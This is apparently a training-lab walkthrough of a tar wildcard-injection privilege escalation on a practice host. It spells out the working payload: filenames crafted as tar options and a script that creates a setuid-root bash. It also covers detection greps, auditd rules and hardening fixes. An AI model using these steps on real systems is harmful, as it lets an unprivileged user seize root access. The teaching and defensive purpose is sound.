# C02 · Station E — Tar Wildcard Injection

> **Chapter:** [[Chapter-02-Overview]] · **Host:** `hollow-backup-01` · **Foothold:** `labuser1 : password123`
> **Primitive:** craft filenames in a world-writable data directory so that root's cron `tar czf ... *` expands them into `tar` options, and `--checkpoint-action=exec=` runs your script as root.
> **Difficulty:** ★★★☆
> **Family:** Argument injection via unquoted globs (CWE-88). The classic "tar wildcard" attack — the hardest of Chapter 02's five not because the exploit is long, but because you have to stop thinking about `tar` and start thinking about the **shell's** expansion pass.

New to this format? Read [[How-A-Chapter-Works]] first. For the chapter-wide map of cron pitfalls, see [[Cron-Privesc-Reference]]. The SUID-bash payload at the end is unpacked in full on [[C02-Station-A-Writable-Cron-Script]] — this page shows the commands but defers the deep dive there.

---

## 1. Mission brief

Hollow's nightly archive dutifully tars `/opt/data` into `/opt/backups/data.tgz` every minute — a backup nobody reviews, writing a tarball nobody reads. The script root runs is locked down. The directory it reaches into is not. Two carefully named files on the next tick, and root hands you a shell.

---

## 2. Recon

You land as `labuser1`. First question, same every time on a cron box: **what runs on a schedule, and as whom?**

```bash
cat /etc/crontab /etc/cron.d/* 2>/dev/null
```

`cat` prints each file to stdout. `/etc/crontab` is the system crontab (each line carries an explicit **user** field: `m h dom mon dow user command`); `/etc/cron.d/*` is drop-in fragments in the same format, and the shell expands `*` to every regular file in the directory — the exact mechanic you are about to abuse. `2>/dev/null` sends stderr to the bit-bucket so "No such file" noise does not drown the signal.

The line that matters for this station:

```text
$ cat /etc/cron.d/rtr-archive
* * * * * root /usr/local/sbin/archive.sh
```

Five `*`s = every minute of every day. Field six is the **user** — `root`. Field seven is the command. The schedule file itself is root-owned, `0644` — you cannot edit it. Look at the script it points to:

```bash
ls -la /usr/local/sbin/archive.sh
cat /usr/local/sbin/archive.sh
```

```text
-rwxr-xr-x 1 root root 102 ... /usr/local/sbin/archive.sh
#!/bin/bash
# archive the data dir -- runs as root via cron
cd /opt/data && /usr/bin/tar czf /opt/backups/data.tgz * >/dev/null 2>&1
```

The script is root-owned and `0755` — only root can edit it, so you cannot plant your payload here (that was Station A). You can only **read** it, and that is enough. Four things to notice on the `tar` line: `cd /opt/data` sets the working directory so every following pathname resolves there; `/usr/bin/tar czf /opt/backups/data.tgz` is `tar` with flags `c` (create), `z` (gzip), `f` (write to the next-named file); `*` is the target list — **an unquoted glob**, which is the hole; `>/dev/null 2>&1` silences stdout and stderr so root's cron will not log the chatter when the exploit fires.

Now look at the directory the glob expands against:

```bash
ls -ld /opt/data
```

```text
drwxrwxrwx 2 root root 4096 ... /opt/data
```

Nine `rwx` characters: owner, group, **other**. Mode `0777`. Any user on the box — labuser1 included — can add, rename, or delete files inside `/opt/data`. Peek at the current contents so you know what the glob already contains:

```bash
ls -la /opt/data
```

```text
drwxrwxrwx 2 root root 4096 ... .
drwxr-xr-x 1 root root 4096 ... ..
-rw-r--r-- 1 root root   12 ... readme.txt
```

One real file, `readme.txt`, owned by root. You cannot modify it (directory permissions let you remove or rename it, but you do not need to). Confirm you can create files:

```bash
id
touch /opt/data/.canary && ls -la /opt/data/.canary && rm /opt/data/.canary
```

```text
uid=1000(labuser1) gid=1000(labuser1) groups=1000(labuser1)
-rw-r--r-- 1 labuser1 labuser1 0 ... /opt/data/.canary
```

The bug is now in one sentence: root's cron is about to run `tar czf /opt/backups/data.tgz *` from a directory **you can plant files in**, and `*` is expanded by the shell *before* `tar` ever sees it.

---

## 3. The flaw

**An unquoted shell wildcard in a privileged command runs over a directory the attacker controls — so filenames become command-line arguments, and `tar`'s `--checkpoint-action=exec=` turns one of those arguments into a root-level `exec`.**

---

## 4. The exploit

Three files, one tick. Everything happens inside `/opt/data`.

```bash
cd /opt/data
cat > pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
chmod +x pwn.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh pwn.sh'
```

Walk each line.

| Line | What it does |
|------|--------------|
| `cd /opt/data` | Enter the directory root will tar. Every file you create now lands there. |
| `cat > pwn.sh <<'EOF' … EOF` | A **here-document**: text between `<<'EOF'` and `EOF` is piped into `cat`, which writes it to `pwn.sh`. Quoting `'EOF'` turns off shell expansion inside the body. |
| `#!/bin/bash` | The **shebang**. The kernel reads the first two bytes; on `#!`, it runs the named interpreter on the rest of the file. The checkpoint action invokes `sh pwn.sh` explicitly, so the shebang is defensive. |
| `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash` | The SUID-bash primitive. Because **root's cron** runs this, the destination is root-owned; setuid+setgid (mode `6777`) promote future runners to root. Digit-by-digit breakdown on [[C02-Station-A-Writable-Cron-Script]] section 4a. |
| `chmod +x pwn.sh` | Add the execute bit. |
| `touch -- '--checkpoint=1'` | Create an empty file named literally `--checkpoint=1`. The `--` tells `touch` "end of options — treat what follows as a positional argument." Single quotes keep the shell from interpreting the string. |
| `touch -- '--checkpoint-action=exec=sh pwn.sh'` | The second weaponised filename. The space between `sh` and `pwn.sh` is part of the filename — Linux filenames permit spaces — and that space becomes a word separator inside the `exec=` value `tar` hands to a shell. |

Verify the plant landed. The order in which `/opt/data` now lists matters, because `*` expands in sorted order by default:

```bash
ls -la /opt/data
```

```text
-rw-r--r-- 1 labuser1 labuser1    0 ... --checkpoint=1
-rw-r--r-- 1 labuser1 labuser1    0 ... --checkpoint-action=exec=sh pwn.sh
-rwxr-xr-x 1 labuser1 labuser1   72 ... pwn.sh
-rw-r--r-- 1 root     root       12 ... readme.txt
```

Sorted ASCII puts `-` (0x2D) ahead of letters, so both `--checkpoint…` names sit at the top — which means they land on the `tar` command line **before** the real data files. That is the whole point.

Now wait for the tick and collect:

```bash
sleep 65
ls -la /tmp/rootbash
```

```text
-rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash
```

The `s` in the owner- and group-execute slots confirms setuid + setgid. Fire the shell:

```bash
/tmp/rootbash -p
```

```text
rootbash-5.2# id
uid=1000(labuser1) gid=1000(labuser1) euid=0(root) egid=0(root) groups=0(root),1000(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

`-p` is non-negotiable — without it, bash notices `euid != uid` and demotes the effective UID back to 1000. Full explanation on [[C02-Station-A-Writable-Cron-Script]] section 4c; [[SUID-Privesc-Reference]] has the kernel-level theory.

---

## 5. Why it works (the mechanic)

Three layers hand off to each other, each behaving as documented.

1. **The shell expands `*` before executing `tar`.** Bash does *not* pass the literal `*` to `tar`. Before `execve()`, bash walks the current directory, builds a sorted list of matching filenames, and splices that list into argv.
2. **`tar` parses its argv like any GNU tool.** Positional arguments that start with `-` are options; it never checks the filesystem to confirm `--checkpoint-action=…` is a real option versus a real filename. At `tar`'s level, a shell-expanded filename and an admin-typed option are indistinguishable.
3. **`--checkpoint-action=exec=CMD` runs `CMD` through a shell.** `--checkpoint=N` fires `tar`'s checkpoint hook every N records; `=1` means every record. The `exec=` action builds a command string and hands it to a shell, which word-splits your filename value into `sh pwn.sh` and runs it from the current directory (`/opt/data`) as root.

Put it together. The command that actually runs inside root's cron, after the shell is done, looks like:

```text
/usr/bin/tar czf /opt/backups/data.tgz \
  --checkpoint=1 \
  '--checkpoint-action=exec=sh pwn.sh' \
  pwn.sh \
  readme.txt
```

`tar` reads `--checkpoint=1`, arms the counter. Reads `--checkpoint-action=exec=sh pwn.sh`, arms the hook. Starts archiving; hits record 1, fires the hook — `sh pwn.sh` runs as root, your payload executes, `/tmp/rootbash` becomes a setuid-root copy of bash. `tar` continues and adds `pwn.sh` and `readme.txt` to the tarball, which is why the archive is still produced and nobody notices.

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0s` | labuser1 | Plant `pwn.sh` + two `touch --` calls in `/opt/data`. |
| `T+0..60s` | cron (as root) | Sleeps until the next minute boundary. |
| `T+~60s` | root (via bash) | `cd /opt/data`, expands `*` → argv = `--checkpoint=1`, `--checkpoint-action=exec=sh pwn.sh`, `pwn.sh`, `readme.txt`. |
| `T+~60s` | root (via tar) | Parses options, arms checkpoint action, begins archiving. |
| `T+~60s` | root (via tar's hook) | `sh -c 'sh pwn.sh'` → payload runs. |
| `T+~60s` | root (via pwn.sh) | `cp /bin/bash /tmp/rootbash` and `chmod 6777 /tmp/rootbash`. |
| `T+~61s` | labuser1 | `/tmp/rootbash -p; cat /root/flag.txt` → `R2R{…}`. |

---

## 6. Pitfalls

Six snags that catch almost everyone exactly once.

### 6a. `touch --checkpoint=1` without `--` just errors out

Forget the `--` and `touch` tries to parse your filename as an option:

```text
$ touch --checkpoint=1
touch: unrecognized option '--checkpoint=1'
```

GNU's `--` convention means "no more options" — every positional argument after it is taken literally, even if it starts with `-`. Always `touch -- '--checkpoint=1'`. Same for `rm`, `mv`, `cp` when the name starts with `-`. To delete later: `rm -- '--checkpoint=1' '--checkpoint-action=exec=sh pwn.sh'`.

### 6b. Glob sort order matters

Bash's `*` expansion is sorted (`LC_COLLATE` order, usually C/ASCII on servers). `-` is ASCII 0x2D, ahead of `.` and all letters, so `--checkpoint*` lands first in argv. That is exactly what `tar` needs: option-looking words have to be parsed before any real filename so the checkpoint action is armed before archiving starts. If the admin had quoted the glob (`"*"`) or used `--` (`tar czf … -- *`), the bug would die.

### 6c. Spaces in filenames are allowed, and this exploit relies on it

The filename `--checkpoint-action=exec=sh pwn.sh` has one space. On the filesystem it is one file; on `tar`'s command line it is one argv entry. `tar` hands `sh pwn.sh` to a shell, which word-splits inside the `exec=` value for you — one short filename inside `/opt/data` whose contents you own is the robust pattern.

### 6d. Cleanup — those filenames will re-fire every minute

Once `--checkpoint-action=exec=sh pwn.sh` sits in `/opt/data`, every subsequent tick re-runs your payload. Noisy, and loud if there is monitoring. From your `rootbash`:

```bash
/tmp/rootbash -p -c 'rm -- "/opt/data/--checkpoint=1" "/opt/data/--checkpoint-action=exec=sh pwn.sh" "/opt/data/pwn.sh"'
```

### 6e. The classic rootbash pitfalls, carried over from Station A

Three bite you here too, verbatim: (1) `/tmp` has the sticky bit (`drwxrwxrwt`), so you cannot `rm /tmp/rootbash` as labuser1 — remove it from inside the rootbash. (2) Do **not** `mkdir /tmp/rootbash` thinking you are "preparing the path" — `cp SRC DEST` with an existing directory DEST copies the source *into* it, giving you `/tmp/rootbash/bash`, not `/tmp/rootbash`. (3) A stale `/tmp/rootbash` from a previous station may still be setuid-root; overwrite it cleanly rather than trusting a copy you did not just create. See [[C02-Station-A-Writable-Cron-Script]] sections 6a–6c for the full table.

### 6f. `-p`, `LD_PRELOAD`, and writable RPATH

Same as every cron station. `/tmp/rootbash` without `-p` hands you a labuser1 shell and you blame the hijack: bash drops the inherited `euid=0` on startup unless `-p` is passed, specifically to defeat ambient setuid shells. `LD_PRELOAD=…` and writable-RPATH tricks do not save a botched run either — the dynamic linker drops `LD_PRELOAD`/`LD_LIBRARY_PATH` and sanitises RPATH when `AT_SECURE=1`, which it is for setuid binaries. [[C01-Station-E-Shared-Object-Hijack]] walks that end to end.

---

## 7. Blue team: detect

Two one-liners catch this exact bug class on any Linux box.

**Find cron-run scripts that use an unquoted wildcard inside a vulnerable command:**

```bash
grep -RhnE 'tar|chown|chmod|rsync|zip|7z|scp' \
  $(grep -RhE '^\*' /etc/crontab /etc/cron.d 2>/dev/null \
    | awk '{for (i=1;i<=NF;i++) if ($i ~ /^\//) print $i}' | sort -u) \
  2>/dev/null \
  | grep -E '[^"\x27]\*([[:space:]]|$)'
```

Pull every absolute path mentioned by `/etc/crontab` or `/etc/cron.d/*`, grep those scripts for common archive / file-op commands, and keep any line where an unquoted `*` appears at end of argument. Flags: `grep -R` recurses; `-h` suppresses file headers; `-n` adds line numbers; `-E` is extended regex. The final regex `[^"\x27]\*([[:space:]]|$)` keeps lines where `*` is not preceded by `"` or `'` and is followed by whitespace or end of line.

Pair with a mode check on the directories those scripts operate on:

```bash
find / -xdev -type d -perm -0002 ! -path '/proc/*' ! -path '/sys/*' 2>/dev/null
```

`find /` walks from filesystem root. `-xdev` does not cross mount points. `-type d` is directories only. `-perm -0002` matches entries where **at least** the other-write bit is set — the leading `-` means "all of these bits." Any world-writable directory that is also the `cd` target of a cron-run `tar *` / `chown *` / `chmod *` is Station E waiting to happen.

**Runtime alerting — a `sh` child of `tar` is nearly always wrong.** auditd rules:

```text
-a always,exit -F arch=b64 -S execve -F exe=/bin/sh -F euid=0 -k rtr_sh_root
-w /opt/data -p wa -k rtr_data_write
```

Linux audit **cannot filter on parent-process exe path directly** — the `ppid` field only accepts a numeric PID, so a rule like `-F ppid=/usr/bin/tar` is rejected at load time. Instead, we catch every `execve` of `/bin/sh` that runs as root and triage after the fact: review hits with `ausearch -k rtr_sh_root` and flag any event whose parent `comm` is `tar` (or where the working directory is `/opt/data`). The watch on `/opt/data` catches new filenames starting with `-` landing in the data dir; `-p wa` audits writes and attribute changes.

---

## 8. Blue team: fix

Two commands close this specific hole:

```bash
chown root:root /opt/data
chmod 0755 /opt/data
```

Owner and group root (apply recursively with `chown -R root:root /opt/data` so no stray subdirectory offers a side door). Mode `0755` is owner `rwx`, group `r-x`, other `r-x`: only root can create or rename files inside; users can still read the archived directory if its content is meant to be public. If it isn't, `0750` with an appropriate group.

Structural fixes — the directory lock-down above closes this exact instance, but the **command** is still booby-trapped against any future writable directory. Fix that too:

- **Never run `tar *` (or any `*`) over an untrusted directory.** Use `--` to end option parsing and an explicit list, or pipe a list from `find`:

  ```bash
  # Safe: -- stops option parsing; files are read as positional args only.
  cd /opt/data && /usr/bin/tar czf /opt/backups/data.tgz -- *

  # Safer: no glob at all; feed the file list over NUL-delimited input.
  find /opt/data -mindepth 1 -maxdepth 1 -print0 \
    | /usr/bin/tar czf /opt/backups/data.tgz --null -T - -C /opt/data
  ```

- **Use `-C dir .` so filenames cannot be read as options.** `tar czf out.tgz -C /opt/data .` tars the directory from the root up, with every path prefixed `./` — nothing in argv looks like an option.
- **Run backups as an unprivileged service account**, not root. The script does not need root to read `/opt/data` once it is normally permissioned; the archive target can stay root-writable via setgid-group ownership. A backup user that is never root cannot be hijacked into one.
- **CI/monitoring rule:** no cron-run script may use an unquoted glob inside a directory not owned `0755 root:root`. A nightly `grep -RnE '\*([[:space:]]|$)'` across `/etc/cron.d`, `/etc/crontab`, and `/usr/local/sbin` catches regressions.

---

## 9. What you learned

- **The shell runs before `tar` does.** The entire wildcard-injection class lives in that one sentence. `*`, `?`, `[a-z]` — every glob — is expanded by the shell into argv before `exec`. Whatever `tar` (or `chown`, `chmod`, `rsync`, `scp`, `zip`, `7z`) sees is already the attacker's choice when the attacker controls filenames in the globbed directory.
- **Argument injection (CWE-88) generalises far beyond `tar`.** `chown --reference=/tmp/attacker-owned *`, `rsync -e 'sh -c pwn' *`, `scp -S /tmp/pwn.sh *` — any command that accepts `--long-option=value` and is run with an unquoted wildcard over a writable directory is a candidate. Carry the recon pattern — unquoted glob + writable directory + privileged caller — into every engagement.
- **Quoting is not style.** `tar czf out.tgz "*"` passes the literal string `*` to tar (which errors). `tar czf out.tgz -- *` keeps the glob but stops option parsing. Pick either; never leave a privileged `*` naked.
- **The payload is universal, the trigger is per-station.** The `rootbash` one-two ends every station in Chapter 02 and most in [[Chapter-01-Overview]]; what changes is *where you put it* — a writable script ([[C02-Station-A-Writable-Cron-Script]]), a sourced config ([[C02-Station-B-Writable-Sourced-Config]]), a drop directory ([[C02-Station-C-Writable-Drop-Dir]]), a PATH shim ([[C02-Station-D-Cron-PATH-Hijack]]), or filenames that become `tar` options (here).
- **`uid` vs `euid` still rules the ending.** Setuid on a root-owned executable promotes the runner's effective UID to the owner's; `-p` stops bash from undoing it. If this is still fuzzy, re-read [[SUID-Privesc-Reference]] — it will save you from the "exploit didn't work" moment on every future box.

Chapter 02 ends here. Five independent ways to turn one minute of patience into a root shell on `hollow-backup-01`. Through-line: *a scheduled job is root's code on a timer — root wins by running the minimum privilege needed, over root-owned files in root-owned directories, with absolute paths, parsed configs, and quoted globs.* Carry the `find` and `grep` patterns from each station's section 7 into [[Blue-Team-Playbook]]; the next chapter raises the stakes.
